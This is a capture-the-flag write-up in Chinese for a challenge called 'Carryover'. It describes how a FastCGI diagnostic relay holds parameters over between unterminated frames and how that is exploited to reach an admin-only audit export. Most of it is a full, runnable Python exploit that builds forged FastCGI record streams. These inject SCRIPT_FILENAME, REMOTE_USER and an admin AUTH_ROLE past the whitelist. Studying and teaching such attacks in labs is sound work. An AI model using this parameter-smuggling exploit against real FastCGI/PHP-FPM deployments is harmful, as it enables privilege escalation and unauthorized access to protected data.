Carryover · 参数残留 解题报告

一、基本情况

目标地址：http://xxx/
测试账号：alice / Audit2026!
租户：northwind-fin
附件：carryover.zip，内含 README.md、API.md、NETWORK.md

题目背景是 northwind-fin 的一次审计异常：审计日志里出现了一条审计导出记录，操作者是 alice，但 alice 在系统里只有 User 角色。我们需要以黑盒方式重现这条记录，并从生产机取得 /flag。

登录接口是 POST /api/login，请求体为 JSON，成功后下发 csid cookie。GET /api/tenant/info 会返回当前用户、当前角色和租户角色目录。实测返回：

{"tenant":"northwind-fin","user":"alice","yourRole":"User","roleCatalog":["User","Admin-a9406b"],"note":"roles are tenant-wide identifiers; holding a role is what matters"}

管理员角色标识带随机后缀，每次实例都会变，脚本里要动态读取。用普通会话访问 /audit/export 会得到：

{"error":"insufficient role","note":"audit plane is not reachable from web tier"}

ops-diag.html 和 assets/ops-diag.js 暴露了内部诊断入口：POST /internal/diag/fcgi，登录后可用，请求体为 base64 编码的 FastCGI record 流，服务端解析后把后端响应原样返回。

二、信息收集与黑盒试探

1、先按正常 FastCGI 客户端的方式组装请求：BEGIN_REQUEST、PARAMS、空的 PARAMS 结束记录、STDIN、END_REQUEST。通过诊断入口发送后，能拿到 PHP 后端的响应头、响应体，末尾还会多出一段 {"blocked":[...]}，说明入口对 FastCGI 参数做了筛选。

2、逐个往 PARAMS 里加参数并观察 blocked 列表，可以摸清白名单。允许通过的参数名有 REQUEST_METHOD、QUERY_STRING、CONTENT_TYPE、CONTENT_LENGTH、HTTP_HOST、REQUEST_URI、SERVER_PORT、HTTP_COOKIE。其余参数名都会被记录到 blocked 并剔除，包括 SCRIPT_FILENAME、SCRIPT_NAME、REMOTE_USER、AUTH_ROLE、HTTP_X_ROLE、PHP_VALUE、PHP_ADMIN_VALUE 等。直接拿 PHP_VALUE 或 PHP_ADMIN_VALUE 打 auto_prepend_file 没有效果，白名单确实生效了。

3、试过参数名加 NUL、加空格、改大小写、把一个参数拆到两个 PARAMS 记录里等办法。加 NUL 或空格的名字会被当成非法名字拦截；拆到不同记录里的半截参数会被解析器丢掉，不能形成绕过。

4、继续观察多请求流时发现了一个反常点。同一个数据流里放两个完整的 FastCGI 请求，前一个请求的 HTTP_COOKIE 会被后一个请求沿用，后一个请求的 REQUEST_URI 会覆盖前一个；只要整个流里出现过空的 PARAMS 记录，入口就按正常白名单路径处理。这个现象说明入口并没有严格按 FastCGI 请求边界解析，而是把所有 PARAMS 记录里的参数攒在一起，并用空 PARAMS 记录判断这一帧是否已经结束。题目的“参数残留”就落在这里。

5、排查过程中，诊断 www 池的某个 worker 因为之前残留的 PHP ini 配置，在返回内容前带出了 /opt/carryover/relay.py 的全文。源码印证了黑盒阶段观察到的行为，也直接给出了状态机规则。下面按源码逻辑说明。

三、漏洞点与关键突破

诊断中继对客户端记录流的解析逻辑大致是：

params 从所有非空 PARAMS 记录里依次取出；stdin 从所有 STDIN 记录里拼接；只要出现一条内容长度为 0 的 PARAMS 记录，terminated 就置为真。它并不要求每个 FCGI 请求各自带结束记录，也不关心请求 id 和 BEGIN_REQUEST 边界。

中继维护了一组全局状态：carryover、carryover_stdin、dirty。处理逻辑如下：

1、如果当前帧没有出现空的 PARAMS，即 unterminated，中继不派发请求，而是把原始参数存进 carryover，把 dirty 置为真，返回 {"status":"pending"}。

2、如果此前 dirty 为真，而且当前帧出现了空的 PARAMS，即 terminated，中继会把 carryover 直接丢弃，走正常白名单 sanitize 逻辑。这是因为“正常结束的下一帧”被视为一个全新请求，残留状态不会生效。

3、如果此前 dirty 为真，当前帧仍然 unterminated，中继就把两帧合并：先取当前帧里出现过的参数名，从上一帧的 carryover 中拿出同名参数的原值；再补上当前帧里属于白名单且还没被继承的参数；最后补 GATEWAY_INTERFACE、SERVER_PROTOCOL、REMOTE_ADDR 这几个默认项。合并结果不经过白名单，也不添加 FORCED 参数，直接派发。

正常 terminated 路径会强制加入这些参数：

SCRIPT_FILENAME = /var/www/html/index.php
SCRIPT_NAME = /index.php
REMOTE_USER = alice
AUTH_ROLE = user

然后根据合并后的 SCRIPT_FILENAME 选择后端：等于 /var/www/audit/audit.php 时走诊断的 audit 池，地址是 /run/php/audit.sock；否则走 www 池，地址是 127.0.0.1:9003。

于是绕过方式就确定了：第一帧不带空 PARAMS，把 SCRIPT_FILENAME、REMOTE_USER、AUTH_ROLE 等不允许出现在正常请求里的参数全部塞进去，先让中继把它们停在 carryover 里；第二帧也不带空 PARAMS，只要重复这些参数名，中继就会用第一帧里的值进行派发。第二帧里的值本身不会生效，它只负责“点名”要继承哪些参数。

审计侧的认证依赖 FastCGI 环境参数。正常情况下中继会把 REMOTE_USER 固定成 alice、把 AUTH_ROLE 固定成 user；走残留路径时这两个值都由攻击者控制。把 REMOTE_USER 保持为 alice，把 AUTH_ROLE 改成角色目录里的管理员标识，再让 SCRIPT_FILENAME 指向 /var/www/audit/audit.php，就能以 alice 的身份调用审计导出，记录下来的 actor 仍然是 alice，但权限判断看到的是管理员角色。这正好对应题目里那条“actor 是普通会计 alice、动作却是管理员才能发起的审计导出”的异常记录。

四、利用与还原过程

1、用 alice 登录，取得 csid，再访问 /api/tenant/info，动态取出管理员角色标识，例如本实例的 Admin-a9406b。

2、先发送一个带空 PARAMS 的正常结束帧，把中继里可能遗留的 carryover 清掉。这个动作在复现时很关键，否则前一次异常测试留下的状态可能干扰本次利用。

3、构造第一帧。包含 BEGIN_REQUEST 和一条非空 PARAMS 记录，后面不要跟空的 PARAMS 记录，让这一帧保持 unterminated。PARAMS 内容为：

SCRIPT_FILENAME = /var/www/audit/audit.php
SCRIPT_NAME = /audit/audit.php
REQUEST_METHOD = GET
REQUEST_URI = /audit/export
QUERY_STRING =
HTTP_HOST = localhost
SERVER_PORT = 80
REMOTE_USER = alice
AUTH_ROLE = 管理员角色标识
HTTP_COOKIE = csid=...

发送后返回 {"status":"pending"}，说明参数已被停在 carryover 中。

4、构造第二帧，同样不带空 PARAMS，只重复第一帧里的所有参数名，值随便写，例如都写 x。中继收到后按上面的合并规则取出第一帧的同名参数，SCRIPT_FILENAME 命中审计脚本，请求被派发到 audit 池。响应类型是 text/plain，正文就是 flag。

5、注意第一帧与第二帧之间不要插入任何带空 PARAMS 的正常请求，否则 carryover 会被直接清掉，第二帧会被当成普通请求处理。第二帧里 SCRIPT_FILENAME 这个名字必须出现，否则合并后的脚本路径不会命中审计脚本。

五、脚本运行命令

脚本只依赖 Python 3 标准库。在 work 目录下的 Carryover 文件夹中执行：

python solve.py http://xxxxxx

也可以省略地址参数，直接执行 python solve.py，脚本默认使用上面的实例地址。

六、利用脚本

```python
import base64
import http.cookiejar
import json
import re
import struct
import sys
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://xxx"
USER = "alice"
PASS = "Audit2026!"

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def http_json(path, data=None, headers=None):
    req = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    with opener.open(req, timeout=30) as resp:
        return resp.read()


def fcgi_record(kind, req_id, body=b""):
    pad = (-len(body)) % 8
    return struct.pack(">BBHHBB", 1, kind, req_id, len(body), pad, 0) + body + b"\x00" * pad


def enc_len(n):
    if n < 128:
        return bytes([n])
    return struct.pack(">I", n | 0x80000000)


def enc_pairs(pairs):
    out = bytearray()
    for name, value in pairs:
        nb = name.encode()
        vb = value.encode()
        out += enc_len(len(nb)) + enc_len(len(vb)) + nb + vb
    return bytes(out)


def terminated_frame(pairs):
    return (
        fcgi_record(1, 1, struct.pack(">HB5x", 1, 0))
        + fcgi_record(4, 1, enc_pairs(pairs))
        + fcgi_record(4, 1, b"")
        + fcgi_record(5, 1, b"")
        + fcgi_record(3, 1, struct.pack(">IB3x", 0, 0))
    )


def unterminated_frame(pairs):
    return (
        fcgi_record(1, 1, struct.pack(">HB5x", 1, 0))
        + fcgi_record(4, 1, enc_pairs(pairs))
    )


def post_fcgi(stream):
    body = base64.b64encode(stream)
    req = urllib.request.Request(
        BASE + "/internal/diag/fcgi",
        data=body,
        headers={"Content-Type": "text/plain"},
    )
    with opener.open(req, timeout=30) as resp:
        return resp.read()


http_json(
    "/api/login",
    data=json.dumps({"user": USER, "pass": PASS}).encode(),
    headers={"Content-Type": "application/json"},
)
cookie = "; ".join(f"{c.name}={c.value}" for c in jar)
info = json.loads(http_json("/api/tenant/info"))
admin_role = next(
    (r for r in info["roleCatalog"] if r.lower().startswith("admin")),
    next((r for r in info["roleCatalog"] if r != "User"), ""),
)
print("admin role:", admin_role)

post_fcgi(
    terminated_frame(
        [
            ("REQUEST_METHOD", "GET"),
            ("REQUEST_URI", "/api/tenant/info"),
            ("HTTP_HOST", "localhost"),
            ("HTTP_COOKIE", cookie),
        ]
    )
)

forged = [
    ("SCRIPT_FILENAME", "/var/www/audit/audit.php"),
    ("SCRIPT_NAME", "/audit/audit.php"),
    ("REQUEST_METHOD", "GET"),
    ("REQUEST_URI", "/audit/export"),
    ("QUERY_STRING", ""),
    ("HTTP_HOST", "localhost"),
    ("SERVER_PORT", "80"),
    ("REMOTE_USER", USER),
    ("AUTH_ROLE", admin_role),
    ("HTTP_COOKIE", cookie),
]
first = post_fcgi(unterminated_frame(forged))
print("park response:", first.decode("utf-8", "replace"))
second = post_fcgi(unterminated_frame([(name, "x") for name, _ in forged]))
text = second.decode("utf-8", "replace")
match = re.search(r"flag\{[^}\r\n]+\}", text)
if match:
    print(match.group(0))
else:
    print(text)
```

七、最终 flag

本题为动态 flag，按题目说明不在 WP 中写死。运行脚本后最后一行输出的 flag{...} 即为本题 flag。
